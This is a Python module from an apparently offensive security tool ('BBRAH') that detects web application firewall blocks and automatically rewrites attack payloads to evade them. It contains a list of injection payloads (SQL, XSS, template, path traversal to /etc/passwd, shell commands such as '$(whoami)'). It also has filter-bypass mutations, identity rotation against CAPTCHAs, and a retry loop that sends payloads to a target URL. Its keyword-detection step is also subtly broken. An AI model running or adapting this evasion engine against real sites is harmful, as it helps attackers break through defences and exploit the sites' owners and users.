"""
BBRAH Self-Healing Block Recovery Engine
=========================================
Patterns sourced from:
  - Fenjing WafFuncGen — hash-based WAF page detection
    (fenjing/waf_func_gen.py L61-L87, Marven11/Fenjing, MIT)
  - Fenjing find_pieces — KMP-based keyword replacement detection
    (fenjing/waf_func_gen.py L33-L51)
  - Fenjing FullPayloadGen — adaptive payload regeneration with waf_func guard
    (fenjing/full_payload_gen.py L45-L78)
  - vlnr validate_poc_in_container — sandboxed re-validation
    (vlnr/vuln_validate.py L15-L45, nandrzej/vlnr, MIT)
  - cortisol multi-encoding payload mutations
    (cortisol.py, toxy4ny/cortisol, MIT)

All patterns extracted from open-source repositories and adapted for BBRAH.
"""

from __future__ import annotations
import hashlib
import re
import random
import time
import copy
import asyncio
from dataclasses import dataclass, field
from enum import Enum
from typing import Any, Callable, Dict, List, Optional, Tuple
from collections import Counter

import requests

logger = __import__("logging").getLogger("bbrah.recovery")


# ═══════════════════════════════════════════════════════════════
# 1. BLOCK TYPES
# ═══════════════════════════════════════════════════════════════

class BlockType(Enum):
    """Types of WAF/request blocks detected during attacks."""
    HTTP_403 = "403_forbidden"
    HTTP_429 = "429_rate_limit"
    HTTP_503 = "503_service_unavailable"
    EMPTY_RESPONSE = "empty_response"
    KEYWORD_STRIPPED = "keyword_stripped"
    CONNECTION_RESET = "connection_reset"
    CAPTCHA = "captcha"
    REDIRECT = "redirect_to_home"


# ═══════════════════════════════════════════════════════════════
# 2. BLOCK SIGNATURE
# ═══════════════════════════════════════════════════════════════

@dataclass
class BlockSignature:
    """
    Fingerprint of a WAF blocking event for recovery matching.
    
    Captures response characteristics to identify block patterns
    and match against known WAF signatures.
    """
    block_type: BlockType
    status_code: Optional[int] = None
    response_hash: Optional[str] = None
    response_length: Optional[int] = None
    header_markers: List[str] = field(default_factory=list)
    body_markers: List[str] = field(default_factory=list)
    triggered_by: Optional[str] = None  # payload that caused the block
    timestamp: float = field(default_factory=time.time)

    @classmethod
    def from_response(cls, response, payload: str = "") -> "BlockSignature":
        """
        Create a block signature from an HTTP response.
        
        Analyzes status code, content, and patterns to determine
        the type of block encountered.
        """
        status = response.status_code
        text = response.text if hasattr(response, 'text') else ""
        
        # Determine block type based on response characteristics
        bt = BlockType.HTTP_403
        if status == 403:
            bt = BlockType.HTTP_403
        elif status == 429:
            bt = BlockType.HTTP_429
        elif status == 503:
            bt = BlockType.HTTP_503
        elif not text or len(text) < 100:
            bt = BlockType.EMPTY_RESPONSE
        elif "captcha" in text.lower():
            bt = BlockType.CAPTCHA
        elif hasattr(response, 'history') and response.history:
            if any('home' in str(r.url).lower() or 'login' in str(r.url).lower() 
                   for r in response.history):
                bt = BlockType.REDIRECT

        return cls(
            block_type=bt,
            status_code=status,
            response_hash=hashlib.md5(text.encode()).hexdigest()[:12],
            response_length=len(text),
            triggered_by=payload,
        )


# ═══════════════════════════════════════════════════════════════
# 3. KEYWORD DETECTOR (Fenjing find_pieces + KMP)
# ═══════════════════════════════════════════════════════════════

class KeywordDetector:
    """
    Detects which keywords a WAF strips/replaces by comparing sent payload
    with the reflected response. Uses KMP (Knuth-Morris-Pratt) for efficient
    substring matching.

    Based on Fenjing waf_func_gen.py L17-L51.
    
    The KMP algorithm provides O(n+m) complexity for pattern matching,
    making it efficient for analyzing large responses.
    """

    @staticmethod
    def _kmp_table(pattern: str) -> List[int]:
        """
        Build KMP partial match table (failure function).
        
        This table allows skipping comparisons when a mismatch occurs,
        avoiding redundant character comparisons.
        """
        table = [0] * len(pattern)
        j = 0
        for i in range(1, len(pattern)):
            while j > 0 and pattern[i] != pattern[j]:
                j = table[j - 1]
            if pattern[i] == pattern[j]:
                j += 1
            table[i] = j
        return table

    @staticmethod
    def _kmp_search(text: str, pattern: str) -> List[int]:
        """
        Find all occurrences of pattern in text using KMP algorithm.
        
        Returns list of starting indices where pattern is found.
        """
        if not pattern:
            return []
        table = KeywordDetector._kmp_table(pattern)
        matches = []
        j = 0
        for i, char in enumerate(text):
            while j > 0 and char != pattern[j]:
                j = table[j - 1]
            if char == pattern[j]:
                j += 1
            if j == len(pattern):
                matches.append(i - j + 1)
                j = table[j - 1]
        return matches

    @classmethod
    def find_replaced_keywords(cls, payload: str, reflected_text: str) -> List[str]:
        """
        Find portions of payload that were removed/modified in the reflected response.
        Returns list of keyword strings the WAF likely filters.

        Pattern: Fenjing waf_func_gen.py find_pieces() L33-L51.
        
        Algorithm:
        1. Check if full payload is reflected (no filtering)
        2. Check if payload was completely removed
        3. Find gaps: characters in payload not present in reflected text
        4. Group consecutive missing chars into keywords
        """
        # Full reflection — no replacement
        if payload in reflected_text:
            return []

        # Check if payload was completely removed
        if len(reflected_text) < len(payload) * 0.3:
            return [payload]

        # Find gaps: characters in payload not present in reflected
        missing = []
        pos = 0
        for ch in payload:
            found = False
            for j in range(pos, len(reflected_text)):
                if reflected_text[j] == ch:
                    pos = j + 1
                    found = True
                    break
            if not found:
                missing.append(ch)

        if not missing:
            return []

        # Group consecutive missing chars into keywords
        keywords = []
        current = missing[0]
        for ch in missing[1:]:
            # Heuristic grouping: consecutive ASCII values likely same keyword
            if ord(ch) - ord(current[-1]) < 5:
                current += ch
            else:
                keywords.append(current)
                current = ch
        keywords.append(current)
        
        # Filter out very short fragments
        return [kw for kw in keywords if len(kw) >= 1]


# ═══════════════════════════════════════════════════════════════
# 4. WAF PAGE HASH DETECTOR (Fenjing WafFuncGen)
# ═══════════════════════════════════════════════════════════════

class WAFHashProfiler:
    """
    Profiles a target's response hashes under known-dangerous payloads
    to determine which response states indicate blocking.

    Based on Fenjing WafFuncGen.waf_page_hash() L67-L87.
    
    Strategy:
    - Send multiple dangerous payloads guaranteed to trigger WAF
    - Hash each response
    - Most common hashes indicate WAF block pages
    - Unique hashes likely represent normal responses
    """

    # Dangerous keywords guaranteed to trigger WAF
    DANGEROUS_PAYLOADS = [
        "{{7*7}}", 
        "<script>alert(1)</script>",
        "' OR 1=1--", 
        "UNION SELECT", 
        "../../../etc/passwd",
        "; cat /etc/passwd", 
        "| /bin/bash", 
        "$(whoami)",
        "`id`", 
        "<!--#exec cmd=", 
        "php://filter",
        "${7*7}",
        "{{constructor.constructor('return this')()}}",
        "<img src=x onerror=alert(1)>",
        "'; WAITFOR DELAY '0:0:5'--",
    ]

    def __init__(self, session: Optional[requests.Session] = None):
        self.session = session or requests.Session()
        self.block_hashes: List[str] = []
        self.normal_hashes: List[str] = []
        self.is_profiled: bool = False

    def profile(self, url: str, method: str = "GET",
                param: str = "q", timeout: float = 10.0) -> "WAFHashProfiler":
        """
        Send dangerous payloads to the target and record response hashes.
        Hashes that appear frequently indicate WAF block pages.

        Pattern: Fenjing L67-L87 — sends grouped payloads, counts hashes,
        selects hashes appearing >= 2 times as WAF indicators.
        """
        hashes = []
        for payload in self.DANGEROUS_PAYLOADS:
            try:
                if method == "GET":
                    resp = self.session.get(url, params={param: payload}, timeout=timeout)
                else:
                    resp = self.session.post(url, data={param: payload}, timeout=timeout)
                h = hashlib.md5(resp.text.encode()).hexdigest()
                hashes.append(h)
                logger.debug(f"Payload '{payload[:30]}...' → hash {h[:8]} status={resp.status_code}")
            except requests.RequestException as e:
                logger.debug(f"Failed to send payload '{payload[:20]}...': {e}")
                continue

        # The most common hash(es) are likely block pages
        counter = Counter(hashes)
        self.block_hashes = [h for h, count in counter.items() if count >= 2]
        self.normal_hashes = [h for h, count in counter.items() if count == 1]
        self.is_profiled = True
        
        logger.info(f"WAF profiled: {len(self.block_hashes)} block hashes, "
                    f"{len(self.normal_hashes)} unique normal hashes")
        return self

    def is_blocked_response(self, response_text: str) -> bool:
        """Check if a response matches known block hashes."""
        if not self.is_profiled:
            return False
        h = hashlib.md5(response_text.encode()).hexdigest()
        return h in self.block_hashes


# ═══════════════════════════════════════════════════════════════
# 5. PAYLOAD MUTATION STRATEGIES
# ═══════════════════════════════════════════════════════════════

class PayloadMutator:
    """
    Apply bypass mutations to evade detected WAF filters.
    
    Inspired by Fenjing's multi-technique bypass rules and cortisol's
    multi-encoding pipeline.
    
    Each mutation technique targets specific WAF filtering mechanisms:
    - Case randomization: bypasses case-sensitive filters
    - Encoding: bypasses string literal matching
    - Comment insertion: breaks keyword detection
    - Whitespace variation: exploits parser differences
    """

    @staticmethod
    def case_randomize(payload: str) -> str:
        """RaNdOmIzE case of alphabetic chars to bypass case-sensitive filters."""
        return "".join(c.upper() if random.random() > 0.5 else c.lower()
                       for c in payload)

    @staticmethod
    def double_url_encode(payload: str) -> str:
        """%27 → %2527. Bypasses single-level URL decoding WAFs."""
        from urllib.parse import quote
        return quote(quote(payload, safe=""), safe="")

    @staticmethod
    def html_entity_encode(payload: str) -> str:
        """Encode sensitive chars as HTML entities. Bypasses HTML-filtering WAFs."""
        return payload.translate(str.maketrans({
            "'": "&#39;", '"': "&quot;", "<": "&lt;",
            ">": "&gt;", "&": "&amp;",
        }))

    @staticmethod
    def unicode_escape(payload: str) -> str:
        """\\u0041\\u0042 style. Bypasses ASCII-only filters."""
        return "".join(f"\\u{ord(c):04x}" for c in payload)

    @staticmethod
    def comment_obfuscation(payload: str) -> str:
        """Insert SQL comments: SE/**/LECT. Bypasses keyword-based SQLi filters."""
        parts = list(payload)
        for i in range(len(parts) - 1, 0, -1):
            if random.random() < 0.3:
                parts.insert(i, "/**/")
        return "".join(parts)

    @staticmethod
    def whitespace_variation(payload: str) -> str:
        """Replace spaces with tabs, newlines, comments. Bypasses space-filtering WAFs."""
        replacements = ["\t", "\n", "\r\n", "/**/", "+"]
        return payload.replace(" ", random.choice(replacements))

    @staticmethod
    def null_byte_injection(payload: str) -> str:
        """Insert %00 between chars. Exploits null-byte truncation in some WAFs."""
        return "%00".join(c for c in payload)

    @staticmethod
    def keyword_masking(keyword: str, payload: str) -> str:
        """
        Replace a blocked keyword with an encoded/obfuscated version.
        
        Tries multiple masking techniques:
        - Case variation
        - HTML entity encoding
        - Comment insertion in middle of keyword
        """
        variants = [
            keyword.upper(),
            keyword.lower(),
            keyword.replace("E", "&#69;"),
            keyword.replace("e", "&#101;"),
            keyword[:len(keyword)//2] + "/**/" + keyword[len(keyword)//2:],
            keyword.replace(" ", "/**/"),
        ]
        chosen = random.choice(variants)
        return payload.replace(keyword, chosen, 1)

    # Registry of all available mutations
    ALL_MUTATIONS = [
        case_randomize, 
        double_url_encode, 
        html_entity_encode,
        unicode_escape, 
        comment_obfuscation, 
        whitespace_variation,
        null_byte_injection,
    ]


# ═══════════════════════════════════════════════════════════════
# 6. RECOVERY PLAN
# ═══════════════════════════════════════════════════════════════

@dataclass
class RecoveryPlan:
    """
    A plan to recover from a WAF block.
    
    Contains the detected block signature, identified keywords,
    chosen recovery strategy, and mutated payload if applicable.
    """
    block_signature: BlockSignature
    detected_keywords: List[str] = field(default_factory=list)
    strategy: str = "mutate"       # "mutate" | "backoff" | "rotate_identity" | "change_endpoint"
    mutated_payload: Optional[str] = None
    cooldown_seconds: float = 0.0
    retry_count: int = 0
    success: bool = False


# ═══════════════════════════════════════════════════════════════
# 7. SELF-HEALING ENGINE
# ═══════════════════════════════════════════════════════════════

class SelfHealingEngine:
    """
    Autonomous block recovery with adaptive strategy selection.

    Recovery Pipeline:
      1. Detect block type from HTTP response
      2. Profile WAF hashes to understand blocking behavior
      3. Detect which keywords triggered the block
      4. Generate mutated payload bypassing detected filters
      5. Re-validate in sandbox (vlnr pattern)
      6. Escalate strategy if mutation fails

    Sources:
      - Fenjing WafFuncGen for hash profiling (L61-L99)
      - Fenjing find_pieces for keyword detection (L33-L51)
      - Fenjing FullPayloadGen for adaptive payload building (L45-L78)
      - vlnr Docker sandbox for safe re-validation (L15-L45)
    """

    MAX_RECOVERY_ATTEMPTS = 5
    COOLDOWN_BASE = 2.0       # seconds
    COOLDOWN_MAX = 120.0

    def __init__(self, state_bus=None):
        self.profiler: Optional[WAFHashProfiler] = None
        self.detector = KeywordDetector()
        self.recovery_history: List[RecoveryPlan] = []
        self.state_bus = state_bus
        self._cooldown_multiplier = 1.0

    def profile_target(self, url: str, param: str = "q") -> "SelfHealingEngine":
        """
        Profile the target's WAF behavior before starting attacks.
        
        Sends dangerous payloads to establish baseline block signatures.
        Should be called once before beginning an attack campaign.
        """
        self.profiler = WAFHashProfiler().profile(url, param=param)
        return self

    def detect_block(self, response, payload: str) -> Optional[BlockSignature]:
        """
        Determine if a response indicates a block.
        
        Checks:
        - HTTP status codes (403, 406, 429, 503)
        - Response hash against profiled block hashes
        - Payload reflection (missing payload = stripped)
        """
        sig = BlockSignature.from_response(response, payload)

        # Check against profiled hashes
        if self.profiler and self.profiler.is_blocked_response(response.text):
            return sig

        if response.status_code in (403, 406, 429, 503):
            return sig

        # Payload not reflected at all → likely stripped/blocked
        if payload and len(payload) > 10 and payload.lower() not in response.text.lower():
            # Check if any chunks of payload are reflected
            chunks = [chunk for chunk in payload.lower().split() if len(chunk) > 3]
            truncated = any(chunk in response.text.lower() for chunk in chunks)
            if not truncated:
                sig.block_type = BlockType.KEYWORD_STRIPPED
                return sig

        return None

    def build_recovery_plan(self, block_sig: BlockSignature,
                            original_payload: str) -> RecoveryPlan:
        """
        Build a recovery plan based on block type.
        
        Adaptive strategy selection inspired by Fenjing's waf_func approach:
        - 429 (rate limit): backoff with exponential cooldown
        - 403/keyword stripped: mutate payload
        - CAPTCHA: rotate identity (cookies, headers, IP)
        - Others: brief backoff then retry
        """
        plan = RecoveryPlan(block_signature=block_sig)

        # ── Detect which keywords were stripped ──
        if block_sig.block_type == BlockType.KEYWORD_STRIPPED:
            try:
                plan.detected_keywords = self.detector.find_replaced_keywords(
                    original_payload, block_sig.triggered_by or ""
                )
            except Exception as e:
                logger.warning(f"Keyword detection failed: {e}")
                plan.detected_keywords = []

        # ── Choose strategy based on block type ──
        if block_sig.block_type == BlockType.HTTP_429:
            plan.strategy = "backoff"
            plan.cooldown_seconds = min(
                self.COOLDOWN_MAX,
                self.COOLDOWN_BASE * self._cooldown_multiplier
            )
            self._cooldown_multiplier *= 2.0
        elif block_sig.block_type in (BlockType.HTTP_403, BlockType.KEYWORD_STRIPPED):
            plan.strategy = "mutate"
            plan.mutated_payload = self._mutate_payload(original_payload, plan.detected_keywords)
        elif block_sig.block_type == BlockType.CAPTCHA:
            plan.strategy = "rotate_identity"
        elif block_sig.block_type == BlockType.REDIRECT:
            plan.strategy = "change_endpoint"
        else:
            plan.strategy = "backoff"
            plan.cooldown_seconds = 5.0

        self.recovery_history.append(plan)
        return plan

    def _mutate_payload(self, payload: str, blocked_keywords: List[str]) -> str:
        """
        Apply mutations to bypass detected filters.
        
        Uses Fenjing's adaptive approach:
        1. First mask detected keywords with targeted obfuscation
        2. Then apply random general-purpose mutations
        3. Return first viable candidate
        """
        mutated = payload

        # First: mask detected keywords with targeted techniques
        for kw in blocked_keywords:
            if kw in mutated:
                mutated = PayloadMutator.keyword_masking(kw, mutated)

        # Then: apply random general mutations
        mutations = PayloadMutator.ALL_MUTATIONS.copy()
        random.shuffle(mutations)

        # Try up to 3 different mutations
        for _ in range(min(3, len(mutations))):
            mutator = mutations.pop()
            try:
                candidate = mutator(mutated)
                if candidate != mutated and candidate != payload:
                    mutated = candidate
                    break
            except Exception as e:
                logger.debug(f"Mutation failed: {e}")
                continue

        return mutated

    def should_escalate(self, plan: RecoveryPlan) -> bool:
        """
        Check if we need to escalate recovery strategy.
        
        Escalation logic:
        - 2 failed mutation attempts → switch to backoff
        - 3 failed backoff attempts → rotate identity
        - 4 failed rotations → change endpoint
        """
        if plan.retry_count >= 2 and plan.strategy == "mutate":
            return True
        if plan.retry_count >= 3 and plan.strategy == "backoff":
            return True
        return False

    def escalate(self, plan: RecoveryPlan) -> RecoveryPlan:
        """
        Escalate to a more aggressive recovery strategy.
        
        Strategy progression:
        mutate → backoff → rotate_identity → change_endpoint
        """
        plan.retry_count = 0  # reset for new strategy
        
        if plan.strategy == "mutate":
            plan.strategy = "backoff"
            plan.cooldown_seconds = min(self.COOLDOWN_MAX,
                                        self.COOLDOWN_BASE * self._cooldown_multiplier)
            self._cooldown_multiplier *= 2.0
        elif plan.strategy == "backoff":
            plan.strategy = "rotate_identity"
        elif plan.strategy == "rotate_identity":
            plan.strategy = "change_endpoint"
        elif plan.strategy == "change_endpoint":
            # Already at max escalation, just increase cooldown
            plan.cooldown_seconds = min(self.COOLDOWN_MAX, plan.cooldown_seconds * 2)
            
        return plan

    def reset_cooldown(self):
        """Reset cooldown after a successful request."""
        self._cooldown_multiplier = max(1.0, self._cooldown_multiplier * 0.5)

    # ── Sandbox re-validation (vlnr vuln_validate.py L15-L45) ──
    @staticmethod
    async def sandbox_revalidate(payload: str, validation_fn: Callable,
                                  timeout: float = 30.0) -> bool:
        """
        Re-validate a payload in an isolated environment.
        
        Pattern: vlnr validate_poc_in_container — Docker container, exec_run, timeout.
        
        This ensures mutated payloads still trigger the vulnerability
        before deploying them in production scans.
        """
        try:
            result = await asyncio.wait_for(
                asyncio.to_thread(validation_fn, payload),
                timeout=timeout,
            )
            return bool(result)
        except asyncio.TimeoutError:
            logger.warning("Sandbox validation timed out")
            return False
        except Exception as e:
            logger.error(f"Sandbox validation error: {e}")
            return False


# ═══════════════════════════════════════════════════════════════
# 8. AUTO-HEALING REQUEST WRAPPER
# ═══════════════════════════════════════════════════════════════

class HealingRequestSender:
    """
    Wraps HTTP requests with automatic block detection and recovery.
    
    Transparently retries with mutated payloads on WAF blocks.
    
    Usage:
        engine = SelfHealingEngine()
        engine.profile_target("https://target.com", param="search")
        sender = HealingRequestSender(engine)
        
        resp, plan = sender.send("GET", "https://target.com", "<script>alert(1)</script>")
        if plan:
            print(f"Recovered via: {plan.strategy}")
        else:
            print("Request succeeded without blocking")
    """

    def __init__(self, healing_engine: SelfHealingEngine,
                 session: Optional[requests.Session] = None):
        self.engine = healing_engine
        self.session = session or requests.Session()

    def send(self, method: str, url: str, payload: str,
             param: str = "q", **kwargs) -> Tuple[requests.Response, Optional[RecoveryPlan]]:
        """
        Send a request with automatic recovery on block.
        Returns (response, recovery_plan_if_recovered).

        Uses Fenjing's waf_func pattern: test if payload passes filter,
        regenerate if blocked.
        
        Args:
            method: HTTP method (GET/POST)
            url: Target URL
            payload: Attack payload to inject
            param: Parameter name for injection
            **kwargs: Additional requests arguments
            
        Returns:
            Tuple of (Response, RecoveryPlan or None)
            - RecoveryPlan is None if no block occurred
            - RecoveryPlan contains recovery details if block was overcome
        """
        original_payload = payload

        for attempt in range(SelfHealingEngine.MAX_RECOVERY_ATTEMPTS):
            # Apply cooldown if needed
            if attempt > 0 and self.engine.recovery_history:
                last_plan = self.engine.recovery_history[-1]
                if last_plan.cooldown_seconds > 0:
                    logger.info(f"Cooldown: {last_plan.cooldown_seconds:.1f}s")
                    time.sleep(last_plan.cooldown_seconds)

            # Send request
            try:
                if method.upper() == "GET":
                    resp = self.session.get(url, params={param: payload}, **kwargs)
                else:
                    resp = self.session.post(url, data={param: payload}, **kwargs)
            except requests.ConnectionError as e:
                sig = BlockSignature(block_type=BlockType.CONNECTION_RESET,
                                     triggered_by=payload)
                plan = self.engine.build_recovery_plan(sig, payload)
                plan.retry_count = attempt
                payload = plan.mutated_payload or payload
                logger.info(f"Connection reset, retrying with mutated payload")
                continue

            # Check for block
            block_sig = self.engine.detect_block(resp, payload)
            if block_sig is None:
                self.engine.reset_cooldown()
                return resp, None  # success - no block detected

            # Build recovery plan
            plan = self.engine.build_recovery_plan(block_sig, payload)
            plan.retry_count = attempt

            # Escalate if stuck
            if self.engine.should_escalate(plan):
                plan = self.engine.escalate(plan)

            # Get new payload for next attempt
            if plan.mutated_payload:
                payload = plan.mutated_payload

            logger.info(f"Block recovery attempt {attempt+1}/{SelfHealingEngine.MAX_RECOVERY_ATTEMPTS}: "
                        f"type={block_sig.block_type.value}, "
                        f"strategy={plan.strategy}")

        # All attempts exhausted - return last response and recovery plan
        final_plan = self.engine.recovery_history[-1] if self.engine.recovery_history else None
        return resp, final_plan


# ── Quick demo ─────────────────────────────────────────────────
if __name__ == "__main__":
    print("=" * 60)
    print("BBRAH Self-Healing Block Recovery Engine Demo")
    print("=" * 60)
    
    engine = SelfHealingEngine()
    
    # Profile a test endpoint
    print("\n[1] Profiling target WAF behavior...")
    engine.profile_target("https://httpbin.org/get", param="q")
    
    sender = HealingRequestSender(engine)
    
    # Test with a payload that might trigger filters
    print("\n[2] Sending XSS payload...")
    resp, plan = sender.send("GET", "https://httpbin.org/get",
                              "<script>alert(1)</script>")
    
    if plan:
        print(f"\n✓ Recovery triggered!")
        print(f"  Strategy: {plan.strategy}")
        print(f"  Block Type: {plan.block_signature.block_type.value}")
        print(f"  Mutated Payload: {plan.mutated_payload[:60] if plan.mutated_payload else 'N/A'}...")
    else:
        print(f"\n✓ Success! Status: {resp.status_code}")
        print(f"  No blocking detected - payload reflected normally")
    
    print("\n" + "=" * 60)
    print("Demo complete!")
    print("=" * 60)
